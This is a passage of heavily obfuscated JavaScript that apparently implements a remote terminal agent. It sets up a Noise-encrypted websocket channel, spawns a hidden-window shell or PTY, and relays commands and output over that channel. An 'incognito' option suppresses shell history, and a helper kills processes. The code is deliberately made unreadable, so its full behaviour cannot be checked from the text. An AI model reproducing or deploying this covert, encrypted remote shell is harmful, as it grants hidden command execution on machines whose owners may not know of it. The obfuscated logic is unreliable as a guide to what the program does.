                    return d + f;
                },
                'nvnIU': function (d, f) {
                    return d + f;
                },
                'XcmGr': '[KMODE]\x20🚀\x20KMODE=2',
                'UkULN': nF(0x375),
                'NnmvY': '\x20(QUIC\x20传输)',
                'SZatp': function (d, f) {
                    return d + f;
                },
                'pcVlx': function (d, f) {
                    return d + f;
                },
                'pHOVj': nF(0xfe),
                'mCCck': nF(0xa3e)
            }, c = a0aH[nF(0xdc7)] === !![];
        if (b[nF(0xe9e)](a0aH['KMODE'], '2') && this[nF(0x6fc)]()) {
            a0S[nF(0xc59)](b[nF(0x7c7)](b['nvnIU'](b[nF(0x542)], c ? 'q' : ''), b[nF(0x337)]) + (c ? b[nF(0xc5)] : '')), a['onDomainChange'] = (d, f) => {
                const nG = nF;
                this[nG(0x8a7)](f);
            }, a[nF(0x9d1)](a0aH[nF(0x1163)], ![], c, { 'source': nF(0xa3e) })[nF(0x4ca)](d => d && d[nF(0xdf4)] ? this[nF(0x5a1)](d[nF(0xdf4)]) : undefined)[nF(0x3e6)](() => {
            });
            return;
        }
        a0S[nF(0xc59)](b['nvnIU'](b[nF(0xd9)](b[nF(0x1144)](nF(0x110e), c ? 'q' : ''), b['pHOVj']), c ? b['NnmvY'] : '')), a[nF(0x100e)] = (d, f) => {
            const nH = nF;
            this[nH(0x1183)](f);
        }, a[nF(0x9d1)](a0aH[nF(0x1163)], ![], c, { 'source': b[nF(0x594)] })[nF(0x4ca)](d => {
            const nI = nF;
            d && d[nI(0xdf4)] ? this['writeDomainFile'](d[nI(0xdf4)]) : a0S['info'](b[nI(0xb9)]);
        })[nF(0x3e6)](d => {
            const nJ = nF;
            a0S[nJ(0xd20)](nJ(0xefa)[nJ(0x10da)](d[nJ(0x163)]));
        }), this['startStdinListener']();
    }
}
const a0cX = '123';
function a0cY(a) {
    const nK = a0dc;
    return ''[nK(0x10da)](a0aH[nK(0xfd5)] || '', '-')[nK(0x10da)](a);
}
function a0cZ(a) {
    const nL = a0dc;
    return ''[nL(0x10da)](a)[nL(0x10da)](a0cX);
}
function a0d0(a, b = null, c = null) {
    const nM = a0dc, d = {
            'IJqNi': function (h, i) {
                return h === i;
            },
            'FJcqF': function (h, i) {
                return h < i;
            },
            'mczFd': nM(0xf69),
            'faSzd': function (h, i) {
                return h(i);
            },
            'rIQsX': nM(0x93f),
            'qhLRv': function (h, i) {
                return h < i;
            }
        };
    let f;
    if (b === null || d['IJqNi'](b, undefined)) {
        const h = a0aH[nM(0xfd5)] || '';
        if (d['FJcqF'](h[nM(0x77b)], 0x3))
            return nM(0x1139)[nM(0x10da)](h[nM(0x77b)], '<3),\x20无法派生上报名');
        if (!a0cW['_SHZAL_NAME_CHARS'][nM(0x367)](h))
            return d['mczFd'];
        f = ''['concat'](h, '-')['concat'](a);
    } else
        f = String(b);
    const g = d['IJqNi'](c, null) || d['IJqNi'](c, undefined) ? d[nM(0x15d)](a0cZ, f) : d[nM(0x15d)](String, c);
    if (f[nM(0x77b)] < 0x3)
        return nM(0x71f)[nM(0x10da)](f['length'], nM(0x633));
    if (!a0cW[nM(0xd1b)][nM(0x367)](f))
        return d[nM(0x27e)];
    if (d[nM(0xced)](g['length'], 0x8))
        return nM(0x4bd)[nM(0x10da)](g[nM(0x77b)], '<8,\x20shz.al\x20平台密码约束)');
    return null;
}
let a0d1 = null, a0d2 = null;
const a0d3 = new Promise((a, b) => {
    const nN = a0dc, c = {
            'PPEtt': nN(0x57f),
            'vmDWJ': function (d) {
                return d();
            },
            'jdtkY': 'Noise\x20WASM\x20module\x20loaded\x20successfully',
            'WSGOi': function (d) {
                return d();
            },
            'ClarA': function (d, f) {
                return d(f);
            },
            'FcsJV': nN(0xcf),
            'YYFqT': function (d) {
                return d();
            }
        };
    try {
        c['ClarA'](a0y, function (d) {
            const nO = nN;
            if (!d) {
                a0d2 = new Error(c[nO(0x97f)]), a0S[nO(0xd20)]('[WARN]\x20Noise\x20WASM\x20module\x20failed\x20to\x20load:', a0d2[nO(0x163)]), c[nO(0x9c0)](a);
                return;
            }
            a0d1 = d, a0S[nO(0x16d)](c['jdtkY']), c['WSGOi'](a);
        });
    } catch (d) {
        a0d2 = d, a0S[nN(0xd20)](c[nN(0xa84)], d['message']), c[nN(0x82d)](a);
    }
});
process['on'](a0dc(0xde4), (a, b) => {
    const nP = a0dc, c = { 'HCgIL': nP(0xe0d) };
    a0S[nP(0x384)](c['HCgIL'], a);
}), process['on'](a0dc(0xae0), a => {
    const nQ = a0dc, b = { 'hBezI': nQ(0x692) };
    a0S['error'](b['hBezI'], a), process[nQ(0x34f)](0x1);
});
class a0d4 {
    constructor(a, b, c) {
        const nR = a0dc, d = { 'avNmu': '1|0|5|4|6|3|2' }, f = d[nR(0xe87)][nR(0x136)]('|');
        let g = 0x0;
        while (!![]) {
            switch (f[g++]) {
            case '0':
                this[nR(0xf83)] = b;
                continue;
            case '1':
                this['isInitiator'] = a;
                continue;
            case '2':
                this[nR(0x3d8)] = null;
                continue;
            case '3':
                this['sendCipher'] = null;
                continue;
            case '4':
                this[nR(0x4aa)] = ![];
                continue;
            case '5':
                this[nR(0x1016)] = c;
                continue;
            case '6':
                this['hs'] = null;
                continue;
            }
            break;
        }
    }
    async [a0dc(0x932)]() {
        const nS = a0dc, a = {
                'kapGn': nS(0x10df),
                'TGtAD': nS(0xc23)
            };
        await a0d3;
        if (!a0d1)
            throw a0d2 || new Error(a[nS(0x926)]);
        const b = a0d1, c = this[nS(0x7bd)] ? b[nS(0xa72)][nS(0x12d)] : b[nS(0xa72)][nS(0xc9d)];
        this['hs'] = b[nS(0x976)]('Noise_XX_25519_ChaChaPoly_BLAKE2s', c);
        const d = Buffer['from'](nS(0xabc)), f = this[nS(0xf83)] ? Buffer[nS(0x877)](this[nS(0xf83)], a['TGtAD']) : null, g = this['expectedRemotePubB64'] ? Buffer[nS(0x877)](this[nS(0x1016)], nS(0xc23)) : null;
        this['hs'][nS(0xbb1)](d, f, g, null);
    }
    [a0dc(0xb0c)](a) {
        const nT = a0dc, b = {
                'iFubg': function (d, f) {
                    return d > f;
                },
                'DYYJb': function (d, f) {
                    return d === f;
                },
                'uyGii': function (d, f) {
                    return d === f;
                }
            };
        if (this[nT(0x4aa)])
            return Buffer[nT(0xd72)](0x0);
        const c = a0d1;
        a && b[nT(0xe0c)](a[nT(0x77b)], 0x0) && b['DYYJb'](this['hs'][nT(0xec)](), c['constants'][nT(0xee3)]) && this['hs'][nT(0x9b)](a);
        if (b['uyGii'](this['hs'][nT(0xec)](), c[nT(0xa72)][nT(0xdfa)]))
            return this['_splitAndFinish'](), Buffer[nT(0xd72)](0x0);
        if (b['uyGii'](this['hs']['GetAction'](), c[nT(0xa72)][nT(0x472)])) {
            const d = this['hs'][nT(0xe1a)](new Uint8Array(0x0));
            return b['DYYJb'](this['hs'][nT(0xec)](), c['constants']['NOISE_ACTION_SPLIT']) && this[nT(0x15a)](), Buffer[nT(0x877)](d);
        }
        return Buffer[nT(0xd72)](0x0);
    }
    [a0dc(0x15a)]() {
        const nU = a0dc, a = { 'bEgRQ': nU(0xc23) };
        let b = null;
        try {
            b = this['hs'][nU(0xa4a)]();
        } catch (g) {
            b = null;
        }
        const c = this['expectedRemotePubB64'] ? Buffer[nU(0x877)](this[nU(0x1016)], a[nU(0x2ce)]) : null, d = b && c && b[nU(0x77b)] === c['length'] && a0k['timingSafeEqual'](Buffer[nU(0x877)](b), c);
        if (!d)
            throw new Error(nU(0x544));
        const f = this['hs'][nU(0x10b4)]();
        this['sendCipher'] = f[0x0], this['recvCipher'] = f[0x1], this[nU(0x4aa)] = !![];
        try {
            if (this['hs'])
                this['hs'][nU(0xadc)]();
        } catch (h) {
        }
        this['hs'] = null;
    }
    ['encrypt'](a) {
        const nV = a0dc, b = { 'kRMJv': nV(0x324) };
        if (!this[nV(0x4aa)])
            throw new Error(b[nV(0x478)]);
        const c = new Uint8Array(0x0), d = new Uint8Array(a);
        return Buffer[nV(0x877)](this[nV(0xd48)][nV(0xfd)](c, d));
    }
    ['decrypt'](a) {
        const nW = a0dc;
        if (!this['handshakeFinished'])
            throw new Error(nW(0x46f));
        const b = new Uint8Array(0x0), c = new Uint8Array(a);
        return Buffer[nW(0x877)](this[nW(0x3d8)]['DecryptWithAd'](b, c));
    }
    [a0dc(0xadc)]() {
        const nX = a0dc, a = { 'omQvd': nX(0x9fd) }, b = a[nX(0x834)][nX(0x136)]('|');
        let c = 0x0;
        while (!![]) {
            switch (b[c++]) {
            case '0':
                this[nX(0xd48)] = null;
                continue;
            case '1':
                try {
                    if (this[nX(0xd48)])
                        this[nX(0xd48)][nX(0xadc)]();
                } catch (d) {
                }
                continue;
            case '2':
                this[nX(0x3d8)] = null;
                continue;
            case '3':
                try {
                    if (this[nX(0x3d8)])
                        this[nX(0x3d8)][nX(0xadc)]();
                } catch (f) {
                }
                continue;
            case '4':
                try {
                    if (this['hs'])
                        this['hs'][nX(0xadc)]();
                } catch (g) {
                }
                continue;
            case '5':
                this['hs'] = null;
                continue;
            }
            break;
        }
    }
}
class a0d5 {
    constructor(a, b, c, d) {
        const nY = a0dc, f = { 'pCllu': nY(0x68c) }, g = f[nY(0xed2)][nY(0x136)]('|');
        let h = 0x0;
        while (!![]) {
            switch (g[h++]) {
            case '0':
                this['env'] = b;
                continue;
            case '1':
                this[nY(0xf9d)] = 0x0;
                continue;
            case '2':
                this[nY(0x434)] = null;
                continue;
            case '3':
                this['cwd'] = c;
                continue;
            case '4':
                this['args'] = d || [];
                continue;
            case '5':
                this[nY(0x75a)] = a;
                continue;
            case '6':
                this[nY(0x145)] = null;
                continue;
            case '7':
                this['_onExitCb'] = null;
                continue;
            }
            break;
        }
    }
    [a0dc(0x4cc)]() {
        const nZ = a0dc, a = {
                'LapZg': function (c, d) {
                    return c || d;
                },
                'BCwQJ': nZ(0xa4),
                'gCGwH': nZ(0xb72),
                'RRDIi': nZ(0x34f)
            };
        this[nZ(0x434)] = a0s(this['shell'], this[nZ(0x2c1)], {
            'env': this[nZ(0xa18)],
            'cwd': this['cwd'],
            'windowsHide': !![],
            'stdio': [
                a[nZ(0xa56)],
                a[nZ(0xa56)],
                nZ(0xa4)
            ]
        }), this[nZ(0xf9d)] = this['proc'][nZ(0xf9d)] || 0x0;
        const b = this;
        this['proc']['stdout']['on'](a[nZ(0xbad)], c => b[nZ(0x3a0)](c)), this[nZ(0x434)][nZ(0xf01)]['on'](a['gCGwH'], c => b['_emitData'](c)), this[nZ(0x434)]['on'](a[nZ(0xa98)], (c, d) => {
            const o0 = nZ;
            if (b[o0(0x2d4)])
                b[o0(0x2d4)]({
                    'exitCode': c,
                    'signal': a[o0(0xa16)](d, null)
                });
        });
    }
    ['_emitData'](a) {
        const o1 = a0dc, b = { 'WZkEY': 'utf-8' };
        if (this[o1(0x145)])
            this[o1(0x145)](a['toString'](b[o1(0xb0f)]));
    }
    [a0dc(0xad7)](a) {
        return this['_onDataCb'] = a, {
            'dispose': () => {
                const o2 = a0b;
                this[o2(0x145)] = null;
            }
        };
    }
    [a0dc(0xab6)](a) {
        const o3 = a0dc;
        return this[o3(0x2d4)] = a, {
            'dispose': () => {
                const o4 = o3;
                this[o4(0x2d4)] = null;
            }
        };
    }
    [a0dc(0x438)](a) {
        const o5 = a0dc;
        if (!this[o5(0x434)] || !this[o5(0x434)][o5(0xb04)])
            return;
        try {
            this[o5(0x434)]['stdin']['write'](a);
        } catch (b) {
        }
    }
    ['resize']() {
    }
    [a0dc(0x43b)]() {
        const o6 = a0dc;
        try {
            if (this[o6(0x434)])
                this[o6(0x434)]['kill']();
        } catch (a) {
        }
    }
}
class a0d6 {
    constructor() {
        const o7 = a0dc, a = { 'ewkkw': o7(0x105a) };
        this[o7(0xf00)] = null, this[o7(0x9ec)] = null, this[o7(0x146)] = null, this[o7(0x9cb)] = !![], this[o7(0x2fb)] = ![], this[o7(0x7d)] = ![], this[o7(0x5f7)] = a[o7(0x1080)], this['msgQueue'] = [], this[o7(0xaf9)] = [], this['AGENT_PRIVATE_KEY'] = a0aH['NOISE_KEYS_INTERNAL'][o7(0xbbf)]['private_b64'], this[o7(0x3df)] = a0aH[o7(0xdc0)][o7(0xb95)][o7(0x4a3)], this['cipher'] = new a0d4(![], this['AGENT_PRIVATE_KEY'], this[o7(0x3df)]);
    }
    async [a0dc(0xdc6)]() {
        const o8 = a0dc, a = {
                'xKEJD': function (b, c) {
                    return b === c;
                },
                'kkUXU': o8(0x462),
                'WeeGG': function (b, c) {
                    return b === c;
                },
                'hQeny': o8(0x2f3)
            };
        this[o8(0x146)] && a0S['info']('['[o8(0x10da)](this[o8(0x146)], o8(0x40b)));
        if (this['ptyProcess']) {
            a['xKEJD'](process[o8(0x354)], a[o8(0x3f1)]) && this['ptyProcess'][o8(0xf9d)] && this[o8(0x3b1)](this[o8(0xf00)][o8(0xf9d)]);
            try {
                this[o8(0xf00)][o8(0x43b)]();
            } catch (b) {
            }
            this['ptyProcess'] = null;
        }
        if (this[o8(0x3f3)])
            this[o8(0x3f3)][o8(0xadc)]();
        if (this[o8(0x9ec)])
            try {
                a[o8(0x3b8)](this[o8(0x9ec)]['readyState'], this[o8(0x9ec)]['OPEN']) && this['websocket'][o8(0x23b)](0x3e8, a['hQeny']);
            } catch (c) {
            } finally {
                this[o8(0x9ec)] = null;
            }
    }
    [a0dc(0x3b1)](a) {
        const o9 = a0dc, b = {
                'RHuZA': function (c, d, f, g) {
                    return c(d, f, g);
                }
            };
        try {
            b[o9(0xff0)](a0r, o9(0x4ee)[o9(0x10da)](a), { 'windowsHide': !![] }, () => {
            });
        } catch (c) {
        }
    }
    [a0dc(0xf4a)](a) {
        const oa = a0dc, b = {
                'Gmjir': function (c, d) {
                    return c === d;
                },
                'BlfGv': oa(0x105a),
                'GoDUj': oa(0x77e)
            };
        if (b['Gmjir'](this[oa(0x5f7)], b['BlfGv'])) {
            if (this[oa(0xaf9)][oa(0x77b)] > 0x0) {
                const c = this[oa(0xaf9)]['shift']();
                c(a);
            } else
                this[oa(0x3c4)][oa(0x685)](a);
        } else
            this['phase'] === b[oa(0x7bc)] && this[oa(0xca6)](a);
    }
    async [a0dc(0x7ba)]() {
        const ob = a0dc;
        if (this['msgQueue'][ob(0x77b)] > 0x0)
            return this[ob(0x3c4)][ob(0x78d)]();
        return new Promise(a => {
            const oc = ob;
            this['msgResolvers'][oc(0x685)](a);
        });
    }
    async [a0dc(0xeb6)](a) {
        const od = a0dc, b = {
                'gNHZE': function (c, d) {
                    return c(d);
                },
                'Zmwyn': od(0x372),
                'ifElp': function (c, d) {
                    return c > d;
                },
                'PInrO': od(0x7d3),
                'klKYq': od(0x308),
                'zNKho': od(0xc78)
            };
        b[od(0xb03)](a, b['Zmwyn']);
        try {
            await this[od(0x3f3)]['init']();
            const c = await this[od(0x7ba)](), d = this[od(0x3f3)][od(0xb0c)](c);
            d && b[od(0x1138)](d['length'], 0x0) && this[od(0x9ec)][od(0x6a5)](d);
            const f = await this[od(0x7ba)]();
            this[od(0x3f3)][od(0xb0c)](f);
            if (!this[od(0x3f3)][od(0x4aa)])
                throw new Error(b[od(0x4b0)]);
            b[od(0xb03)](a, b[od(0xc81)]);
        } catch (g) {
            b[od(0xb03)](a, '💥\x20握手失败详情:\x20'[od(0x10da)](g[od(0x163)]));
            throw new Error(b[od(0x231)]);
        }
    }
    [a0dc(0x449)]() {
        const oe = a0dc, a = {
                'iPuhC': function (d, f) {
                    return d === f;
                },
                'vVRhW': oe(0x462),
                'JWwfn': oe(0x425),
                'peLeH': oe(0xcdd),
                'XLKKk': oe(0x1003),
                'WcdrS': oe(0x5ac),
                'qPnlM': oe(0x7c0),
                'yzPWl': oe(0x6a1),
                'UcNJY': oe(0x8b1)
            };
        if (a['iPuhC'](process['platform'], a[oe(0x53c)])) {
            const d = process.env.SystemRoot || 'C:\x5cWindows', f = [
                    a0o[oe(0x801)](d, a[oe(0x10d1)], a[oe(0x4c9)], oe(0xad6), a[oe(0xfb)]),
                    process.env.COMSPEC,
                    a0o[oe(0x801)](d, a[oe(0x10d1)], oe(0x795))
                ];
            for (const g of f) {
                if (g && a0l[oe(0xe5d)](g))
                    return g;
            }
            return oe(0x795);
        }
        const b = [
            a[oe(0x5f4)],
            a[oe(0xd11)],
            a[oe(0x1086)]
        ];
        for (const h of b) {
            if (a0l[oe(0xe5d)](h))
                return h;
        }
        const c = process.env.SHELL;
        if (c && a0l[oe(0xe5d)](c))
            return c;
        return a[oe(0x7c1)];
    }
    async ['startSession'](a, b, c, d = ![], f = ![]) {
        const of = a0dc, g = {
                'hVGVd': function (i, j) {
                    return i(j);
                },
                'gxzmL': of(0x6f1),
                'yosYV': of(0x163)
            };
        this['websocket'] = a, this[of(0x146)] = b, this[of(0x2fb)] = d, this[of(0x7d)] = f;
        const h = i => a0S[of(0xc59)](of(0x1141)[of(0x10da)](b, ']\x20')[of(0x10da)](i));
        this[of(0x9cb)] = !c, g['hVGVd'](h, this[of(0x9cb)] ? of(0x4f7) : g[of(0xfad)]), a['on'](g[of(0x2eb)], i => this['_handleRawMessage'](i));
        try {
            this['useNoise'] && await this[of(0xeb6)](h), await this[of(0xd3e)](h);
        } catch (i) {
            h(of(0x1195)['concat'](i[of(0x163)])), await this['cleanup']();
        }
    }
    async ['_runTerminal'](a) {
        const og = a0dc, b = {
                'hMOpS': 'utf-8',
                'PBCJd': function (h, i) {
                    return h === i;
                },
                'wJTMC': function (h, i) {
                    return h(i);
                },
                'gnkPz': function (h, i) {
                    return h(i);
                },
                'jtqxy': og(0xcee),
                'sbSWS': og(0xb93),
                'JttpK': function (h, i) {
                    return h === i;
                },
                'qkSfy': og(0xe79),
                'DNJfP': function (h) {
                    return h();
                },
                'jgVDk': function (h, i) {
                    return h || i;
                },
                'FNSkO': 'pty\x20实现不可用',
                'cjwOK': function (h, i) {
                    return h(i);
                },
                'VOZdU': og(0xc27),
                'HrICl': og(0x722),
                'TxEMh': og(0x462),
                'zpdRR': og(0x1003),
                'wJGEX': '-NoExit',
                'kCluE': 'Set-PSReadLineOption\x20-HistorySaveStyle\x20SaveNothing',
                'XbpiF': function (h, i) {
                    return h(i);
                },
                'PxFkr': og(0x10bd),
                'jtumZ': 'terminal'
            };
        process['platform'] === b[og(0x322)] && b[og(0xdcf)](typeof Bun, b['qkSfy']) && !a0D && !a0E && await b[og(0xfab)](a0R);
        if (!a0D) {
            const h = b['jgVDk'](a0E, b[og(0x25f)]);
            a(og(0x2be)[og(0x10da)](h));
            try {
                this[og(0x9ec)][og(0x23b)](0x3f3, a0I);
            } catch (i) {
            }
            throw new Error(h);
        }
        const c = this[og(0x449)]();
        b[og(0x7ca)](a, '🐚\x20使用\x20Shell\x20路径:\x20'[og(0x10da)](c));
        const d = Object[og(0xfea)]({}, process.env);
        delete d[og(0xcef)], d['TERM'] = b[og(0xdcd)];
        if (!d[og(0xe50)])
            d['LANG'] = b['HrICl'];
        this['incognitoRequested'] && process[og(0x354)] !== og(0x462) && (d[og(0xc6f)] = og(0x85b));
        const f = this[og(0x7d)] && b[og(0xdcf)](process[og(0x354)], b['TxEMh']) && b[og(0xf91)](a0o[og(0x198)](c)[og(0x9f4)](), b[og(0x1136)]) ? [
                b[og(0x1043)],
                '-Command',
                b[og(0x7f2)]
            ] : [], g = b[og(0xfab)](a0T);
        try {
            const j = {
                'name': b[og(0xdcd)],
                'cols': 0x50,
                'rows': 0x18,
                'cwd': g,
                'env': d
            };
            if (b[og(0xdcf)](process[og(0x354)], b[og(0x2f5)]))
                try {
                    this['ptyProcess'] = a0D['spawn'](c, f, j);
                } catch (k) {
                    b[og(0xdf9)](a, og(0xee5)[og(0x10da)](k[og(0x163)])), this[og(0xf00)] = new a0d5(c, d, g, f), this[og(0xf00)][og(0x4cc)]();
                }
            else
                this[og(0xf00)] = a0D['spawn'](c, f, j);
            b[og(0x7ca)](a, og(0x937)['concat'](this[og(0xf00)][og(0xf9d)] || b[og(0x113c)], ')'));
            this[og(0x2fb)] && this[og(0xea9)](c);
            this['phase'] = b[og(0x4f1)];
            while (this[og(0x3c4)][og(0x77b)] > 0x0) {
                const l = this[og(0x3c4)]['shift']();
                this[og(0xca6)](l);
            }
            this[og(0xf00)][og(0xad7)](m => {
                const oh = og;
                try {
                    let n = Buffer['from'](m, b[oh(0xf5)]);
                    this[oh(0x9cb)] && this[oh(0x3f3)] && this['cipher'][oh(0x4aa)] && (n = this[oh(0x3f3)][oh(0xc89)](n)), b[oh(0xf91)](this['websocket']['readyState'], 0x1) && this['websocket'][oh(0x6a5)](n);
                } catch (o) {
                }
            }), this['ptyProcess'][og(0xab6)](({
                exitCode: m,
                signal: n
            }) => {
                const oi = og;
                b['wJTMC'](a, oi(0x108c)[oi(0x10da)](m, oi(0x4a5))[oi(0x10da)](n, ')')), this[oi(0xdc6)]();
            }), this[og(0x9ec)]['on'](og(0x23b), () => {
                const oj = og;
                b[oj(0xb9b)](a, b['jtqxy']), this[oj(0xdc6)]();
            });
        } catch (m) {
            b[og(0xdf9)](a, '💥\x20启动终端失败:\x20'[og(0x10da)](m['message'])), await this[og(0xdc6)]();
            throw m;
        }
    }
    static [a0dc(0x7e2)](a) {
        const ol = a0dc, b = {
                'biFZe': function (d, f) {
                    return d(f);
                },
                'JDHMS': function (d, f) {
                    return d || f;
                }
            };
        let c = a0o['basename'](b['biFZe'](String, a || '')['trim']())[ol(0x9f4)]();
        if (c['endsWith']('.exe'))
            c = c['slice'](0x0, -0x4);
        return b[ol(0xebb)](c, 'sh');
    }
    static ['incognitoNativeApplied'](a) {
        const om = a0dc, b = {
                'WfaTP': function (c, d) {
                    return c === d;
                },
                'ZbiWP': 'win32',
                'oGTQQ': function (c, d) {
                    return c(d);
                },
                'pPaYS': function (c, d) {
                    return c || d;
                },
                'dlzVf': om(0x1003),
                'ShTlq': om(0x795)
            };
        if (b[om(0x44c)](process[om(0x354)], b['ZbiWP'])) {
            const c = a0o[om(0x198)](b[om(0x111b)](String, b['pPaYS'](a, '')))[om(0x9f4)]();
            return c === b[om(0x9ac)] || b['WfaTP'](c, b[om(0x717)]);
        }
        return !![];
    }
    [a0dc(0xea9)](a) {
        const on = a0dc;
        try {
            let b = Buffer[on(0x877)](JSON[on(0xe5f)]({
                'type': on(0xf3f),
                'shell': a0d6[on(0x7e2)](a),
                'path': a,
                'incognito': !!(this[on(0x7d)] && a0d6[on(0xbc0)](a))
            }));
            this['useNoise'] && this[on(0x3f3)] && this[on(0x3f3)][on(0x4aa)] && (b = this[on(0x3f3)][on(0xc89)](b)), this[on(0x9ec)] && this[on(0x9ec)][on(0x119f)] === 0x1 && this[on(0x9ec)]['send'](b);
        } catch (c) {
        }
    }
    [a0dc(0xca6)](a) {
        const oo = a0dc, b = {
                'YWvxa': oo(0x700),
                'CIzNY': function (c, d) {
                    return c === d;
                },
                'pNrZE': oo(0x3a7),
                'hEmHF': function (c, d) {
                    return c === d;
                },
                'JfDUr': 'resize',
                'GqAWC': oo(0xf2c),
                'OLzIM': function (c, d) {
                    return c !== d;
                },
                'HBttD': oo(0xc23)
            };
        if (!this[oo(0xf00)])
            return;
        try {
            const c = Buffer[oo(0x877)](a);
            let d;
            this['useNoise'] ? d = this[oo(0x3f3)][oo(0x2c4)](c) : d = c;
            let f = ![], g = d[oo(0x1165)](b[oo(0xa1d)]);
            if (g[oo(0xa4d)]()[oo(0x1071)]('{'))
                try {
                    const h = JSON[oo(0x29e)](g);
                    f = !![];
                    if (b[oo(0xe89)](h[oo(0x143)], 'heartbeat')) {
                        let i = Buffer[oo(0x877)](JSON[oo(0xe5f)]({ 'type': b[oo(0x796)] }));
                        if (this[oo(0x9cb)])
                            i = this[oo(0x3f3)][oo(0xc89)](i);
                        this['websocket'][oo(0x6a5)](i);
                        return;
                    }
                    if (b[oo(0x106d)](h['type'], b[oo(0xc71)])) {
                        this[oo(0xf00)][oo(0x275)](h[oo(0xd5e)] || 0x50, h[oo(0xf85)] || 0x18);
                        return;
                    }
                    if (b['hEmHF'](h[oo(0x143)], b[oo(0x576)]) && b[oo(0xe1e)](h[oo(0xb72)], undefined)) {
                        let j = b[oo(0xe89)](h['encoding'], b[oo(0xaad)]) ? Buffer[oo(0x877)](h['data'], b[oo(0xaad)])[oo(0x1165)](b['YWvxa']) : h['data'];
                        this[oo(0xf00)][oo(0x438)](j);
                        return;
                    }
                } catch (k) {
                    f = ![];
                }
            !f && this[oo(0xf00)][oo(0x438)](d[oo(0x1165)](oo(0x700)));
        } catch (l) {
            a0S[oo(0xc59)](oo(0x1141)['concat'](this[oo(0x146)], ']\x20⚠️\x20指令处理异常:\x20')['concat'](l[oo(0x163)]));
            if (this['useNoise'])
                this['cleanup']();
        }
    }
}
async function a0d7() {
    const op = a0dc, a = { 'kIXlD': op(0xd30) }, b = await import(op(0xfd6));
    a0B = b[op(0x73b)];
    const c = await import(a[op(0x450)]);
    a0C = c[op(0xe36)];
}
async function a0d8(a = {}) {
    const oq = a0dc, b = {
            'LWRRo': function (j, k) {
                return j === k;
            },
            'HZktk': oq(0xda5),
            'MWHid': oq(0xe28),
            'kYVBA': function (j) {
                return j();
            },
            'JgQRR': oq(0xd5a),
            'ksaZL': oq(0x447),
            'LSJgF': 'Access-Control-Allow-Headers',
            'KVgmX': 'Authorization,\x20Content-Type,\x20MCP-Protocol-Version,\x20Mcp-Method,\x20Mcp-Name,\x20X-Target-Host',
            'upgTm': function (j, k) {
                return j === k;
            },
            'GRFOA': oq(0x8d2),
            'xxbPl': oq(0x3fd),
            'uRTgy': oq(0x4e4),
            'vZsnM': oq(0x5b8),
            'vBXcG': oq(0x102b),
            'IbQRZ': oq(0x15e),
            'QowFO': oq(0x4b5),
            'cUSHM': function (j) {
                return j();
            },
            'xpNip': oq(0x1d6),
            'JJRBY': oq(0xdff),
            'BwwlE': oq(0x515),
            'TEvOa': function (j, k) {
                return j === k;
            },
            'MsdTu': oq(0x384),
            'zfHUE': 'body_too_large',
            'mPFHb': function (j, k) {
                return j(k);
            },
            'QBkLO': function (j, k) {
                return j !== k;
            },
            'eZdal': oq(0x443),
            'rvArm': oq(0x3b9),
            'ZQYcd': oq(0x810),
            'DoZOP': function (j, k) {
                return j === k;
            },
            'WsTiP': oq(0x94e),
            'ukzQU': oq(0xf58),
            'SKckM': function (j, k) {
                return j === k;
            },
            'yEiSB': function (j, k) {
                return j === k;
            },
            'ddqxy': function (j, k) {
                return j === k;
            },
            'dSUOo': oq(0xe27),
            'wogQd': function (j, k) {
                return j < k;
            },
            'vLkbG': oq(0x199),
            'upnxD': function (j, k) {
                return j !== k;
            },
            'TvsNo': oq(0x9a1),
            'hDNVo': oq(0xc30),
            'GumIz': '::1',
            'DyACq': 'GET',
            'sQopO': oq(0xd22),
            'CMVTk': oq(0x117),
            'RNzKO': function (j, k) {
                return j !== k;
            },
            'GgXmu': oq(0xdda),
            'oyouW': oq(0x390),
            'RddnV': 'No\x20active\x20temp\x20key\x20grant',
            'LXpPk': function (j, k) {
                return j / k;
            },
            'qrMNI': 'sha256',
            'RGdTw': oq(0xc41),
            'feKOT': function (j, k, l, m, n, o) {
                return j(k, l, m, n, o);
            },
            'kWfqf': oq(0xba7),
            'siPlD': oq(0x7de),
            'cvbum': oq(0x656),
            'WdWcx': function (j, k) {
                return j + k;
            },
            'SWmwy': function (j, k, l) {
                return j(k, l);
            },
            'lynzj': function (j, k) {
                return j !== k;
            },
            'jnPbO': 'args',
            'qmfrQ': oq(0xe78),
            'BlDTt': 'array',
            'miGIQ': function (j, k, l, m, n) {
                return j(k, l, m, n);
            },
            'NMDTq': function (j, k) {
                return j === k;
            },
            'IAGQH': oq(0x403),
            'ZtiEG': function (j, k) {
                return j >= k;
            },
            'Insdj': function (j, k) {
                return j === k;
            },
            'tNBYl': function (j, k) {
                return j > k;
            },
            'eBEcj': oq(0xf88),
            'ZEhOs': 'text',
            'ZArla': oq(0xf3e),
            'FHlDT': oq(0xabe),
            'tJFYo': function (j, k) {
                return j === k;
            },
            'cLUgF': function (j, k) {
                return j !== k;
            },
            'MquHl': function (j, k, l, m, n) {
                return j(k, l, m, n);
            },
            'grYRy': oq(0xb34),
            'zyEfk': function (j, k, l, m, n) {
                return j(k, l, m, n);
            },
            'CBBjR': oq(0xcdb),
            'eflUz': function (j, k, l, m, n) {
                return j(k, l, m, n);
            },
            'KwwEi': 'Batch\x20requests\x20are\x20not\x20supported',
            'jqJrb': function (j, k, l, m, n) {
                return j(k, l, m, n);
            },
            'PUNWv': function (j, k) {
                return j === k;
            },
            'TownP': oq(0x498),
            'IuQIe': function (j, k, l, m, n) {
                return j(k, l, m, n);
            },
            'TKUMi': function (j, k) {
                return j(k);
            },
            'NpRHY': 'mcp-protocol-version',
            'RctaR': function (j, k) {
                return j === k;
            },
            'AyLxM': oq(0x113),
            'NvypS': function (j, k) {
                return j !== k;
            },
            'ADfmg': function (j, k, l, m) {
                return j(k, l, m);
            },
            'jFBme': oq(0x1181),
            'tMUov': oq(0x2de),
            'McRwm': 'resources/read',
            'KwIaO': oq(0xf74),
            'wTudh': function (j, k) {
                return j - k;
            },
            'uVKCH': function (j, k) {
                return j === k;
            },
            'qmnDu': function (j) {
                return j();
            },
            'Tsuut': oq(0xd8f),
            'jkJzC': function (j, k, l, m) {
                return j(k, l, m);
            },
            'EwNZQ': oq(0xe40),
            'idzWF': function (j, k, l, m) {
                return j(k, l, m);
            },
            'bhtqM': 'private',
            'fVFXE': 'Missing\x20tool\x20name',
            'CFEGd': function (j, k) {
                return j === k;
            },
            'ERRaR': 'resources/list',
            'uJSca': function (j, k, l, m) {
                return j(k, l, m);
            },
            'XzuDn': function (j, k) {
                return j === k;
            },
            'WQTmg': function (j, k, l) {
                return j(k, l);
            },
